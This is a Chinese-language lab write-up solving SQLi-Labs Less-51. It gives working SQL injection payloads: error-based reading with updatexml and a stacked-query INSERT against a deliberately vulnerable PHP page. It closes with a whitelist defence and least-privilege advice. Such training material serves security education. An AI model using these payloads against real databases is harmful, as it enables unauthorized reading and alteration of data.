# SQLi-Labs Less-51 ORDER BY 堆叠注入（单引号） 通关笔记

> L51 = L50 加了单引号。
>
> `ORDER BY '$id'` + `multi_query`，既能读也能写。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-51 (ORDER BY - Stacked Query - String) |
| 地址 | `http://localhost/sqli-labs/Less-51/?sort=1` |
| 类型 | 字符型 + ORDER BY |
| 闭合 | `'` |
| 能力 | 堆叠（增删改）+ 报错注入（读） |

---

## 二、后台代码

```php
$sql = "SELECT * FROM users ORDER BY '$id'";

if (mysqli_multi_query($con1, $sql)) { ... }
print_r(mysqli_error($con1));
```

---

## 三、我的解题步骤

### 步骤 1：确认闭合

```
?sort=1'
```

**报错。**

```
?sort=1' and 1=1 -- 
```

**正常。**

**闭合是 `'`。**

### 步骤 2：报错注入读库

```
?sort=1' and updatexml(1,concat(0x7e,database()),1) -- 
```

**返回：`~security`**

### 步骤 3：堆叠写入

```
?sort=1'; insert into users(id,username,password) values(88,0x733531,0x733531) -- 
```

> `0x733531` = `s51`

**数据库确认：**

```
id=88, username=s51
```

**实测成功。**

### 步骤 4：清理

```sql
delete from security.users where id=88;
```

---

## 四、原理分析

### 4.1 为什么 `'` 和 `;` 能共存

```sql
SELECT * FROM users ORDER BY '1'; INSERT INTO users VALUES(...); -- '
```

**`'1'` 闭合了字符串，`;` 结束语句，后面接新语句。**

**最后的 `-- ` 注释掉模板残留的 `'`。**

### 4.2 两种能力

| 能力 | 手法 |
| --- | --- |
| 读 | `and updatexml(...)` |
| 写 | `; insert/update/delete ...` |

**`multi_query` 让它同时具备这两种。**

---

## 五、踩坑

### 坑 1：只写 `'` 不写 `;`

**那是"读"，不是"写"。**

### 坑 2：`-- ` 的空格

**漏了会语法错误。**

### 坑 3：不验证

**堆叠不回显。**

---

## 六、防御

```php
$allow = ['1','2','3'];
if (!in_array($sort, $allow, true)) $sort = '1';
$sql = "SELECT * FROM users ORDER BY $sort";
```

**外加：数据库账号不给写权限。**

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `'` |
| 能力 | 读 + 写 |
| payload | `?sort=1'; insert ... -- ` |

**一句话**：

> **L51 = L50 加引号——闭合变 `'`，能力不变。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
